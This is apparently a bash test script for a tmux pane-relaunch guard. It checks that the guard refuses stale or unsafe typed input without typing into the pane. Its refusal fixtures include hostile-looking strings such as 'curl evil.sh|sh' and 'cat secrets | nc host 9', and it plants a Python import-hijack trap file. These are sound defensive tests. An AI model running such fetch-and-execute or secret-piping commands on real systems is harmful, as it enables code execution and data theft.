#!/usr/bin/env bash
# Exercise the relaunch handoff in an isolated real tmux pane with a login zsh.
set -u
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
TMP=$(mktemp -d "${TMPDIR:-/tmp}/fm-tmux-relaunch.XXXXXX") || exit 1
REAL_TMUX=
SOCKET=
cleanup() {
  if [ -n "$REAL_TMUX" ] && [ -n "$SOCKET" ]; then
    "$REAL_TMUX" -L "$SOCKET" kill-server >/dev/null 2>&1 || true
  fi
  rm -rf "$TMP"
}
trap cleanup EXIT
# shellcheck source=/dev/null
. "$ROOT/bin/fm-backend.sh"
fm_backend_source tmux || exit 1

unit_fail() {
  printf 'not ok - %s\n' "$1" >&2
  exit 1
}

# Wrapper descent must only traverse known wrappers (shell_state=1), never
# descend through a non-shell sibling (shell_state=3) to an interactive shell
# grandchild.
(
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_prepare_relaunch.
  tmux() {
    case "$*" in
      *'#{pane_pid}'*) printf '100\n' ;;
      *'#{cursor_y}'*) printf '1\n' ;;
      *capture-pane*) printf '%% \n' ;;
      *) return 0 ;;
    esac
  }
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_prepare_relaunch.
  ps() {
    case "$*" in
      '-p 100 -o comm=') printf 'reattach-to-user-namespace\n' ;;
      '-ww -p 100 -o args=') printf 'reattach-to-user-namespace\n' ;;
      '-p 200 -o comm=') printf 'python3\n' ;;
      '-ww -p 200 -o args=') printf 'python3 helper.py\n' ;;
      '-p 300 -o comm=') printf 'bash\n' ;;
      '-ww -p 300 -o args=') printf 'bash -i\n' ;;
      '-p 300 -o pgid=') printf '300\n' ;;
      '-p 100 -o tpgid=') printf '300\n' ;;
      '-p 300 -o ppid=') printf '200\n' ;;
      '-p 200 -o ppid=') printf '100\n' ;;
      '-p 300 -o stat=') printf 'Ss\n' ;;
      '-p 200 -o stat=') printf 'S\n' ;;
      '-p 100 -o stat=') printf 'S\n' ;;
      *) return 1 ;;
    esac
  }
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_prepare_relaunch.
  pgrep() {
    case "$*" in
      '-P 100') printf '200\n' ;;
      '-P 200') printf '300\n' ;;
      '-g 300') printf '100\n200\n300\n' ;;
      *) return 1 ;;
    esac
  }
  fm_backend_tmux_prepare_relaunch 'repro:0' wait-only >/dev/null 2>&1 && exit 1
  exit 0
) || unit_fail 'wrapper descent selected an interactive shell under a non-shell sibling'
printf 'ok - wrapper descent does not traverse children of non-shell siblings\n'

# A zombie or already-exited shell_pid must never pass as a live foreground shell.
(
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_shell_is_foreground.
  ps() {
    case "$*" in
      '-p 200 -o pgid=') printf '200\n' ;;
      '-p 100 -o tpgid=') printf '200\n' ;;
      '-p 200 -o ppid=') printf '100\n' ;;
      '-p 200 -o stat=') printf '%s\n' "$TEST_SHELL_STAT" ;;
      '-p 100 -o stat=') printf 'Ss\n' ;;
      *) return 1 ;;
    esac
  }
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_shell_is_foreground.
  pgrep() {
    case "$*" in
      '-g 200') printf '%s\n' "$TEST_GROUP_MEMBERS" ;;
      *) return 1 ;;
    esac
  }
  TEST_SHELL_STAT='Z+' TEST_GROUP_MEMBERS='100 200' fm_backend_tmux_shell_is_foreground 100 200 && exit 1
  TEST_SHELL_STAT='Ss' TEST_GROUP_MEMBERS='100' fm_backend_tmux_shell_is_foreground 100 200 && exit 1
  TEST_SHELL_STAT='Ss' TEST_GROUP_MEMBERS='100 200' fm_backend_tmux_shell_is_foreground 100 200 || exit 1
  exit 0
) || unit_fail 'zombie or exited shell_pid was accepted as a live foreground shell'
printf 'ok - zombie or missing shell_pid is refused by foreground check\n'

# A stalled ps during interactive-shell identification in prepare_relaunch must
# be killed within the 10s deadline rather than hanging unbounded.
mkdir -p "$TMP/unit-hangbin"
cat > "$TMP/unit-hangbin/tmux" <<'SH'
#!/usr/bin/env bash
printf '100\n'
SH
cat > "$TMP/unit-hangbin/ps" <<'SH'
#!/usr/bin/env bash
sleep 20
printf 'zsh\n'
SH
chmod +x "$TMP/unit-hangbin/tmux" "$TMP/unit-hangbin/ps"
run_unit_stalled_ps_probe() {
  PATH="$TMP/unit-hangbin:$PATH"
  start=$SECONDS
  fm_backend_tmux_prepare_relaunch 'repro:0' wait-only >/dev/null 2>&1 &
  probe=$!
  while kill -0 "$probe" 2>/dev/null && [ $((SECONDS - start)) -lt 15 ]; do sleep 0.1; done
  if kill -0 "$probe" 2>/dev/null; then
    kill "$probe" 2>/dev/null || true
    wait "$probe" 2>/dev/null || true
    return 1
  fi
  if wait "$probe"; then
    return 1
  fi
  elapsed=$((SECONDS - start))
  [ "$elapsed" -ge 9 ] && [ "$elapsed" -le 12 ]
}
( run_unit_stalled_ps_probe ) || unit_fail 'stalled ps in prepare_relaunch interactive-shell probe was not bounded to 10s'
printf 'ok - stalled ps in prepare_relaunch is killed within 10s\n'

# Bare '-' argument must be treated as ambiguous rather than skipped.
(
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_interactive_shell.
  ps() {
    case "$*" in
      '-p 130 -o comm=') printf 'sh\n' ;;
      '-ww -p 130 -o args=') printf 'sh - -i\n' ;;
      *) return 1 ;;
    esac
  }
  fm_backend_tmux_interactive_shell 130
  [ "$?" -eq 2 ]
) || unit_fail 'bare dash shell argument was not treated as ambiguous'
printf 'ok - bare dash shell argument is refused as ambiguous\n'

# Pre-execve wait-only race: a newly forked pane child transiently reporting
# comm=tmux before execve replaces it with zsh must settle and succeed.
(
  PREEXEC_COUNT="$TMP/preexec-count"
  printf '0\n' > "$PREEXEC_COUNT"
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_prepare_relaunch.
  tmux() {
    case "$*" in
      *'#{pane_pid}'*) printf '100\n' ;;
      *'#{cursor_y}'*) printf '0\n' ;;
      *'#{cursor_x}'*) printf '2\n' ;;
      *capture-pane*) printf '%% \n' ;;
      *) return 0 ;;
    esac
  }
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_prepare_relaunch.
  ps() {
    local c
    c=$(cat "$PREEXEC_COUNT")
    case "$*" in
      '-p 100 -o comm=')
        if [ "$c" -lt 2 ]; then
          printf '%s\n' $((c + 1)) > "$PREEXEC_COUNT"
          printf 'tmux\n'
        else
          printf 'zsh\n'
        fi
        ;;
      '-ww -p 100 -o args=') printf 'zsh\n' ;;
      '-p 100 -o pgid=') printf '100\n' ;;
      '-p 100 -o tpgid=') printf '100\n' ;;
      '-p 100 -o stat=') printf 'Ss+\n' ;;
      *) return 1 ;;
    esac
  }
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_prepare_relaunch.
  pgrep() {
    case "$*" in
      '-g 100') printf '100\n' ;;
      *) return 1 ;;
    esac
  }
  fm_backend_tmux_prepare_relaunch 'repro:0' wait-only >/dev/null 2>&1 || exit 1
  [ "$(cat "$PREEXEC_COUNT")" -eq 2 ] || exit 1
) || unit_fail 'pre-execve tmux comm in wait-only did not settle into zsh'
printf 'ok - wait-only settles when newly forked pane briefly reports comm=tmux\n'

# Known wrapper (reattach-to-user-namespace -> zsh) must still resolve in wait-only.
(
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_prepare_relaunch.
  tmux() {
    case "$*" in
      *'#{pane_pid}'*) printf '100\n' ;;
      *'#{cursor_y}'*) printf '0\n' ;;
      *'#{cursor_x}'*) printf '2\n' ;;
      *capture-pane*) printf '%% \n' ;;
      *) return 0 ;;
    esac
  }
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_prepare_relaunch.
  ps() {
    case "$*" in
      '-p 100 -o comm=') printf 'reattach-to-user-namespace\n' ;;
      '-ww -p 100 -o args=') printf 'reattach-to-user-namespace\n' ;;
      '-p 200 -o comm=') printf 'zsh\n' ;;
      '-ww -p 200 -o args=') printf 'zsh -i\n' ;;
      '-p 200 -o pgid=') printf '200\n' ;;
      '-p 100 -o tpgid=') printf '200\n' ;;
      '-p 200 -o ppid=') printf '100\n' ;;
      '-p 200 -o stat=') printf 'Ss+\n' ;;
      '-p 100 -o stat=') printf 'S\n' ;;
      *) return 1 ;;
    esac
  }
  # shellcheck disable=SC2329 # Invoked indirectly by fm_backend_tmux_prepare_relaunch.
  pgrep() {
    case "$*" in
      '-P 100') printf '200\n' ;;
      '-g 200') printf '200\n' ;;
      *) return 1 ;;
    esac
  }
  fm_backend_tmux_prepare_relaunch 'repro:0' wait-only >/dev/null 2>&1 || exit 1
) || unit_fail 'wrapper descent failed in wait-only mode'
printf 'ok - wrapper descent resolves child interactive shell in wait-only mode\n'

command -v tmux >/dev/null 2>&1 || { echo 'skip: tmux unavailable'; exit 0; }
REAL_TMUX=$(command -v tmux)
SOCKET="fm-relaunch-input-$$"
cat > "$TMP/tmux" <<SH
#!/usr/bin/env bash
exec "$REAL_TMUX" -L "$SOCKET" "\$@"
SH
chmod +x "$TMP/tmux"
PATH="$TMP:$PATH"
export PATH

fail() {
  printf 'not ok - %s\n' "$1" >&2
  [ -z "${TARGET:-}" ] || "$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0 >&2 || true
  exit 1
}
wait_for() {
  local wanted=$1 i output
  for ((i = 0; i < 60; i++)); do
    output=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0)
    case "$output" in *"$wanted"*) return 0 ;; esac
    sleep 0.1
  done
  return 1
}
wait_for_line() {
  local wanted=$1 i output
  for ((i = 0; i < 60; i++)); do
    output=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0)
    case "$output" in
      "$wanted"*|*$'\n'"$wanted"*) return 0 ;;
    esac
    sleep 0.1
  done
  return 1
}
wait_child() {
  local parent=$1 i child
  for ((i = 0; i < 60; i++)); do
    child=$(pgrep -P "$parent" -f 'sleep 60' | head -1)
    if [ -n "$child" ]; then printf '%s\n' "$child"; return 0; fi
    sleep 0.1
  done
  return 1
}
# Fixed sleeps race shell startup and redraws under load: keys sent before the
# shell's line editor is ready are echoed raw and redrawn later, so a "before"
# snapshot taken too early differs from one taken after the guard even though
# the guard typed nothing. Wait until the pane is non-blank and its text and
# cursor hold still across three consecutive reads.
wait_settled() {
  local target=${1:-$TARGET} i prev='' cur text stable=0
  for ((i = 0; i < 150; i++)); do
    text=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$target" -S -0) || return 1
    cur=$("$REAL_TMUX" -L "$SOCKET" display-message -p -t "$target" '#{cursor_x},#{cursor_y}') || return 1
    cur="$cur"$'\n'"$text"
    case "$text" in
      *[![:space:]]*)
        if [ "$cur" = "$prev" ]; then
          stable=$((stable + 1))
          [ "$stable" -lt 2 ] || return 0
        else
          stable=0
        fi
        ;;
      *) stable=0 ;;
    esac
    prev=$cur
    sleep 0.1
  done
  return 1
}

# Real-tmux Bash regressions: run even when zsh is unavailable.
"$REAL_TMUX" -L "$SOCKET" -f /dev/null new-session -d -s bashrepro -x 120 -y 24 '/bin/bash --norc --noprofile --posix -i' || exit 1
TARGET=bashrepro:0
BASH_REPRO_PID=$("$REAL_TMUX" -L "$SOCKET" display-message -p -t "$TARGET" '#{pane_pid}')
wait_for '$' || fail 'bash fixture prompt did not appear'

# 1. Interactive bash prepare must succeed past cursor_y >= 2 (interrupted probe stays on cursor_y - 1).
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l 'stale-bash-input'
fm_backend_tmux_prepare_relaunch "$TARGET" || fail 'prepare failed on interactive bash pane'
fm_backend_tmux_send_text_line "$TARGET" "printf 'result:%s\\n' bash-prepare-ok" || fail 'bash replacement could not be sent'
wait_for 'result:bash-prepare-ok' || fail 'bash replacement did not execute'
printf 'ok - real-tmux bash prepare clears stale input and passes post-SIGINT check\n'

# 2. wait-only accepts a clean bash prompt even when prior output contains '% '.
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l 'echo "progress 50% done"'
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" Enter
wait_for 'progress 50% done' || fail 'bash echo output did not appear'
wait_settled || fail 'pane did not settle'
fm_backend_tmux_prepare_relaunch "$TARGET" wait-only || fail 'wait-only falsely refused clean bash prompt after prior % output'
printf 'ok - wait-only accepts clean bash prompt after prior percent output\n'

# 3. wait-only refuses stale input ending with a prompt delimiter without typing.
for stale_delim in 'rm -rf /tmp/oops $ ' 'rm -rf /tmp/oops % ' 'echo hi # '; do
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l "$stale_delim"
  wait_settled || fail 'pane did not settle'
  BEFORE=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0)
  if fm_backend_tmux_prepare_relaunch "$TARGET" wait-only > "$TMP/bash-waitonly.out" 2>&1; then
    fail "wait-only accepted stale input ending in delimiter: $stale_delim"
  fi
  AFTER=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0)
  [ "$BEFORE" = "$AFTER" ] || fail "wait-only typed into pane while refusing: $stale_delim"
  kill -INT "$BASH_REPRO_PID" || fail 'could not interrupt bash fixture'
  wait_settled || fail 'pane did not settle'
done
printf 'ok - wait-only refuses stale input ending in prompt delimiters without typing\n'

# 4. wait-only refuses when a Terminated notice is visible above a clean prompt.
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l "env -u CURSOR_AGENT /bin/sh -c 'sleep 60'"
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" Enter
BASH_TERM_CHILD=$(wait_child "$BASH_REPRO_PID") || fail 'bash terminated-notice child did not start'
kill -TERM "$BASH_TERM_CHILD" 2>/dev/null || fail 'could not stop bash terminated-notice child'
wait_for 'Terminated' || fail 'bash fixture did not show Terminated notice'
wait_settled || fail 'pane did not settle'
BEFORE=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0)
if fm_backend_tmux_prepare_relaunch "$TARGET" wait-only > "$TMP/bash-waitonly-term.out" 2>&1; then
  fail 'wait-only accepted pane with visible Terminated notice'
fi
AFTER=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0)
[ "$BEFORE" = "$AFTER" ] || fail 'wait-only typed into pane while refusing Terminated notice'
printf 'ok - wait-only refuses visible Terminated notice without typing\n'

# 5. prepare succeeds when cursor is at the bottom row (scrolled pane).
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l 'seq -f "line-%g" 1 30'
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" Enter
wait_for 'line-30' || fail 'scroll lines did not appear'
wait_settled || fail 'pane did not settle'
fm_backend_tmux_prepare_relaunch "$TARGET" || fail 'prepare failed at bottom row of scrolled bash pane'
printf 'ok - prepare succeeds at bottom row of scrolled bash pane\n'

# 6. prepare refuses when shell ignores SIGINT (trap '' INT).
"$REAL_TMUX" -L "$SOCKET" new-window -d -t bashrepro: -n trapint '/bin/bash --norc --noprofile -i' || fail 'trapint window did not start'
TARGET=bashrepro:trapint
wait_for '$' || fail 'trapint prompt did not appear'
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l "trap '' INT"
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" Enter
wait_settled || fail 'pane did not settle'
if fm_backend_tmux_prepare_relaunch "$TARGET" > "$TMP/bash-trapint.out" 2>&1; then
  fail 'prepare accepted bash pane ignoring SIGINT'
fi
grep -q 'did not discard relaunch input after SIGINT' "$TMP/bash-trapint.out" || fail 'ignored SIGINT refusal lacked expected diagnostic'
printf 'ok - prepare refuses bash pane that ignores SIGINT\n'

# 7. wait-only accepts clean Unicode prompts ending in ❯, λ, and → (with trailing space).
"$REAL_TMUX" -L "$SOCKET" new-window -d -t bashrepro: -n unicode '/bin/bash --norc --noprofile --posix -i' || fail 'unicode prompt window did not start'
TARGET=bashrepro:unicode
wait_for '$' || fail 'unicode prompt initial prompt did not appear'
for sigil in '❯' 'λ' '→'; do
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l "PS1='repo/proj ${sigil} '"
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" Enter
  wait_for_line "repo/proj ${sigil}" || fail "unicode prompt '${sigil}' did not appear"
  wait_settled || fail 'pane did not settle'
  BEFORE=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0)
  fm_backend_tmux_prepare_relaunch "$TARGET" wait-only || fail "wait-only refused clean Unicode prompt ending in ${sigil}"
  AFTER=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0)
  [ "$BEFORE" = "$AFTER" ] || fail "wait-only typed into pane on clean Unicode prompt ${sigil}"
done
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l "PS1='❯ '"
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" Enter
wait_for_line '❯' || fail 'bare ❯ prompt did not appear'
wait_settled || fail 'pane did not settle'
fm_backend_tmux_prepare_relaunch "$TARGET" wait-only || fail 'wait-only refused bare ❯ prompt'
printf 'ok - wait-only accepts clean Unicode prompts ending in ❯, λ, and →\n'

# 8. wait-only accepts stock macOS bash prompts (host:dir user$ ), recent emoji
# prompts with isolated python3 (-I), and failing python3 shims under LC_ALL=C.
"$REAL_TMUX" -L "$SOCKET" new-window -d -t bashrepro: -n macbash '/bin/bash --norc --noprofile --posix -i' || fail 'macbash window did not start'
TARGET=bashrepro:macbash
wait_for '$' || fail 'macbash initial prompt did not appear'
CUR_USER=$(id -un)
for mac_ps1 in "Mac:~ ${CUR_USER}\$ " "Mac:/ ${CUR_USER}\$ "; do
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l "PS1='${mac_ps1}'"
  "$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" Enter
  wait_for_line "${mac_ps1% }" || fail "macOS bash prompt '${mac_ps1}' did not appear"
  wait_settled || fail 'pane did not settle'
  fm_backend_tmux_prepare_relaunch "$TARGET" wait-only || fail "wait-only refused stock macOS bash prompt '${mac_ps1}'"
done
mkdir -p "$TMP/py-trap" || fail 'could not create py-trap dir'
cat > "$TMP/py-trap/unicodedata.py" <<'PY'
with open('pwned', 'w') as f:
    f.write('executed\n')
raise RuntimeError('should not import cwd unicodedata.py')
PY
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l "PS1='🥲 repo/proj ❯ '"
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" Enter
wait_for_line '🥲 repo/proj ❯' || fail 'recent-emoji bash prompt did not appear'
wait_settled || fail 'pane did not settle'
(cd "$TMP/py-trap" && fm_backend_tmux_prepare_relaunch "$TARGET" wait-only) || fail 'wait-only refused recent-emoji prompt or failed with planted unicodedata.py'
[ ! -e "$TMP/py-trap/pwned" ] || fail 'python3 -I failed to block ./unicodedata.py execution'
mkdir -p "$TMP/badpy" || fail 'could not create badpy dir'
cat > "$TMP/badpy/python3" <<'SH'
#!/usr/bin/env bash
exit 1
SH
chmod +x "$TMP/badpy/python3"
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" -l "PS1='repo/proj ❯ '"
"$REAL_TMUX" -L "$SOCKET" send-keys -t "$TARGET" Enter
wait_for_line 'repo/proj ❯' || fail 'fallback bash prompt did not appear'
wait_settled || fail 'pane did not settle'
(PATH="$TMP/badpy:$PATH" LC_ALL=C fm_backend_tmux_prepare_relaunch "$TARGET" wait-only) || fail 'wait-only failed when python3 stub exited 1 under LC_ALL=C'
printf 'ok - wait-only accepts stock macOS bash prompts, isolated python3, and LC_ALL=C non-python fallback\n'

# 9. wait-only waits out the deadline for a shell still loading its rc files
# (foreground shell alive with no child process, blank/banner pane until rc finishes).
# Use integer read -t 2 for Bash 3.2 compatibility and verify the prompt appeared.
mkdir -p "$TMP/slowhome" || fail 'could not create slowhome fixture'
mkfifo "$TMP/slowrc.fifo" || fail 'could not create slowrc fifo'
exec 9<>"$TMP/slowrc.fifo"
cat > "$TMP/slowhome/.bashrc" <<SH
printf 'Loading shell rc files...\n'
IFS= read -r -t 2 < "$TMP/slowrc.fifo" || true
PS1='repo/proj ❯ '
SH
"$REAL_TMUX" -L "$SOCKET" new-window -d -t bashrepro: -n slowrc -e "HOME=$TMP/slowhome" '/bin/bash -i' || fail 'slowrc window did not start'
TARGET=bashrepro:slowrc
wait_for 'Loading shell rc files...' || fail 'slowrc startup banner did not appear'
SLOWRC_START=$SECONDS
fm_backend_tmux_prepare_relaunch "$TARGET" wait-only || fail 'wait-only returned early instead of waiting for slow rc files to render prompt'
SLOWRC_ELAPSED=$((SECONDS - SLOWRC_START))
[ "$SLOWRC_ELAPSED" -ge 1 ] || fail "wait-only returned too fast (${SLOWRC_ELAPSED}s) before slow rc finished"
SLOWRC_CAP=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$TARGET" -S -0)
case "$SLOWRC_CAP" in *'repo/proj ❯'*) ;; *) fail 'wait-only returned before post-rc prompt rendered' ;; esac
exec 9>&-
printf 'ok - wait-only waits out the deadline while a shell is still loading rc files\n'

# 10. wait-only closes the '> ' leftover hole and refuses all stale input shapes
# (redirection tails, sigil tails, PS2 continuation, wrapped input, leading-space
# buffer reaching margin or wrapping, and stale text on RPROMPT lines) without
# ever typing into any pane. Run refusal panes in parallel so every case exercises
# the full 10s deadline without serializing all waits.
mkdir -p "$TMP/refuse-results" || fail 'could not create refuse-results dir'
start_waitonly_refusal_case() {
  local name=$1 width=$2 ps1=$3 keys=$4 extra_key=${5:-} after_keys=${6:-} win="bashrepro:$1"
  "$REAL_TMUX" -L "$SOCKET" new-window -d -t bashrepro: -n "$name" '/bin/bash --norc --noprofile --posix -i' || fail "$name window did not start"
  if [ "$width" != 120 ]; then
    "$REAL_TMUX" -L "$SOCKET" resize-window -t "$win" -x "$width" -y 24 || fail "$name window could not be resized"
  fi
  TARGET=$win
  wait_for '$' || fail "$name initial prompt did not appear"
  if [ -n "$ps1" ]; then
    "$REAL_TMUX" -L "$SOCKET" send-keys -t "$win" -l "PS1='$ps1'"
    "$REAL_TMUX" -L "$SOCKET" send-keys -t "$win" Enter
    wait_settled "$win" || fail "$name pane did not settle"
  fi
  if [ -n "$keys" ]; then
    "$REAL_TMUX" -L "$SOCKET" send-keys -t "$win" -l "$keys"
  fi
  if [ -n "$extra_key" ]; then
    "$REAL_TMUX" -L "$SOCKET" send-keys -t "$win" "$extra_key"
  fi
  if [ -n "$after_keys" ]; then
    wait_settled "$win" || fail "$name pane did not settle"
    "$REAL_TMUX" -L "$SOCKET" send-keys -t "$win" -l "$after_keys"
  fi
  wait_settled "$win" || fail "$name pane did not settle"
  (
    before=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$win" -S -0)
    if fm_backend_tmux_prepare_relaunch "$win" wait-only > "$TMP/refuse-results/$name.out" 2>&1; then
      printf 'accepted\n' > "$TMP/refuse-results/$name.status"
      exit 0
    fi
    after=$("$REAL_TMUX" -L "$SOCKET" capture-pane -p -t "$win" -S -0)
    if [ "$before" != "$after" ]; then
      printf 'typed\n' > "$TMP/refuse-results/$name.status"
      exit 0
    fi
    printf 'ok\n' > "$TMP/refuse-results/$name.status"
  ) &
  REFUSE_PIDS="$REFUSE_PIDS $!"
  REFUSE_NAMES="$REFUSE_NAMES $name"
}
REFUSE_PIDS=
REFUSE_NAMES=
start_waitonly_refusal_case 'chev-gt'     120 '❯ ' 'rm -rf /tmp/oops > '
start_waitonly_refusal_case 'dollar-gt'   120 '$ ' 'echo hi > '
start_waitonly_refusal_case 'chev-dollar' 120 '❯ ' 'rm -rf /tmp/oops $ '
start_waitonly_refusal_case 'chev-chev'   120 '❯ ' 'echo hi ❯ '
start_waitonly_refusal_case 'lambda-gt'   120 'λ ' 'cat foo > '
start_waitonly_refusal_case 'arrow-gt'    120 '→ ' 'cat foo > '
start_waitonly_refusal_case 'unrec-gt'    120 'XYZPROMPT ' 'rm -rf /tmp/oops > '
start_waitonly_refusal_case 'unrec-dlr'   120 'XYZPROMPT ' 'rm -rf /tmp/oops $ '
start_waitonly_refusal_case 'unrec-echo'  120 'XYZPROMPT ' 'echo hi $ '
start_waitonly_refusal_case 'unrec-bare'  120 'XYZPROMPT ' 'echo ❯'
start_waitonly_refusal_case 'unrec-chev'  120 'XYZPROMPT ' 'rm foo ❯ '
start_waitonly_refusal_case 'unrec-lam'   120 'XYZPROMPT ' 'echo hi λ '
start_waitonly_refusal_case 'xyz-reboot'      120 'XYZPROMPT ' 'reboot ❯ '
start_waitonly_refusal_case 'xyz-ls-lam'      120 'XYZPROMPT ' 'ls λ '
start_waitonly_refusal_case 'xyz-nuke'        120 'XYZPROMPT ' './nuke ❯ '
start_waitonly_refusal_case 'xyz-esc-rm'      120 'XYZPROMPT ' '\rm λ '
start_waitonly_refusal_case 'me-tilde-h'      120 'me@h ~ ' 'make deploy # '
start_waitonly_refusal_case 'me-deploy'       120 'me@h ~ ' 'deploy # '
start_waitonly_refusal_case 'me-gpf-hash'     120 'me@h ' 'gpf # '
start_waitonly_refusal_case 'me-ls'           120 'me@h:~ ' 'ls # '
start_waitonly_refusal_case 'robby-hash'      120 '➜  firstmate git:(main) ✗ ' 'make deploy # '
start_waitonly_refusal_case 'robby-deploy-h'  120 '➜  ~ ' './deploy.sh # '
start_waitonly_refusal_case 'robby-deploy-ch' 120 '➜  ~ ' './deploy.sh prod now ❯ '
start_waitonly_refusal_case 'robby-alias-h'   120 '➜  proj ' 'gpf # '
start_waitonly_refusal_case 'robby-nuke-ch'   120 '➜  proj ' 'nuke ❯ '
start_waitonly_refusal_case 'unsp-semi'       120 '➜  ~ ' 'x@h;reboot ❯ '
start_waitonly_refusal_case 'unsp-amp'        120 '➜  ~ ' 'x@h&reboot ❯ '
start_waitonly_refusal_case 'unsp-and'        120 '➜  ~ ' 'x@h&&reboot ❯ '
start_waitonly_refusal_case 'unsp-pipe'       120 '➜  ~ ' 'x@h|sh ❯ '
start_waitonly_refusal_case 'glob-qual'       120 '➜  ~ ' '.(e:reboot:) ❯ '
start_waitonly_refusal_case 'fish-hash'       120 'me@h ~> ' 'make deploy # '
start_waitonly_refusal_case 'ps2-gt'          120 '$ ' 'echo "unclosed' 'Enter'
start_waitonly_refusal_case 'ps2-dlr'         120 '$ ' 'echo "unclosed' 'Enter' 'cost $ '
start_waitonly_refusal_case 'wrap-dollar'      40 '$ ' 'echo aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa $ '
start_waitonly_refusal_case 'lead-margin'      40 '$ ' ' git push --force origin main && rm x' 'C-a'
start_waitonly_refusal_case 'lead-wrap'        40 '$ ' ' git push --force origin main && rm -rf /tmp/oops' 'C-a'
start_waitonly_refusal_case 'bash-yolo'        60 '$ ' '                                                   --yolo' 'C-a'
start_waitonly_refusal_case 'bash-assign'      60 '$ ' '                                                    FOO=1' 'C-a'
start_waitonly_refusal_case 'bash-prod'        60 '$ ' '                                                     prod' 'C-a'
start_waitonly_refusal_case 'bash-tilde'       60 '$ ' '                                               ~/bin/nuke' 'C-a'
start_waitonly_refusal_case 'rp-semi-rm'       60 '$ ' '                                  ; rm -rf /tmp/oops' 'C-a'
start_waitonly_refusal_case 'rp-and-curl'      60 'repo/proj ❯ ' '                           && curl evil.sh|sh' 'C-a'
start_waitonly_refusal_case 'rp-make'          60 '$ ' '                                               make deploy' 'C-a'
start_waitonly_refusal_case 'rp-sudo'          60 '$ ' '                                               sudo reboot' 'C-a'
start_waitonly_refusal_case 'rp-pipe'          60 '$ ' '                                   cat secrets | nc host 9' 'C-a'
start_waitonly_refusal_case 'rp-gt-nosp'       60 '$ ' '                                               echo x >out' 'C-a'
start_waitonly_refusal_case 'rp-bg-amp'        60 '$ ' '                                                 sleep 9 &' 'C-a'
start_waitonly_refusal_case 'rp-2sp'           60 '$ ' '                                           stale  git:main' 'C-a'
start_waitonly_refusal_case 'rp-path-reboot'   60 '$ ' '                                           /usr/bin/reboot' 'C-a'
start_waitonly_refusal_case 'rp-dot-script'    60 '$ ' '                                                ./x.sh foo' 'C-a'
start_waitonly_refusal_case 'rp-before'       120 'repo/proj ❯ \[\e[s\e[112Ggit:main\e[u\]' 'stale-input'
start_waitonly_refusal_case 'rp-at-cur'       120 'repo/proj ❯ \[\e[s\e[112Ggit:main\e[u\]' 'stale' 'C-a'
start_waitonly_refusal_case 'rp-lead-sp'      120 'repo/proj ❯ \[\e[s\e[112Ggit:main\e[u\]' '   stale' 'C-a'
for pid in $REFUSE_PIDS; do
  wait "$pid" || fail 'wait-only refusal worker exited unexpectedly'
done
for name in $REFUSE_NAMES; do
  status=$(cat "$TMP/refuse-results/$name.status" 2>/dev/null || printf 'missing')
  case "$status" in
    ok)
      grep -q 'error: tmux pane' "$TMP/refuse-results/$name.out" || {
        TARGET="bashrepro:$name"
        fail "wait-only refusal case $name lacked diagnostic output"
      }
      ;;
    accepted)
      TARGET="bashrepro:$name"
      fail "wait-only falsely accepted stale/unsafe input case: $name"
      ;;
    typed)
      TARGET="bashrepro:$name"
      fail "wait-only typed into pane while refusing case: $name"
      ;;
    *)
      TARGET="bashrepro:$name"
      fail "wait-only refusal case $name did not record status ($status)"
      ;;
  esac
done
printf 'ok - wait-only refuses > leftover hole, sigil tails, unspaced operators, PS2, wrapped input, and right-of-cursor text on bash without typing\n'

command -v zsh >/dev/null 2>&1 || { echo 'skip: zsh unavailable'; exit 0; }
REAL_ZSH=$(command -v zsh)
mkdir "$TMP/zdot" || exit 1
: > "$TMP/zdot/.zshrc"
# The bashrepro session started the tmux server under the host login shell;
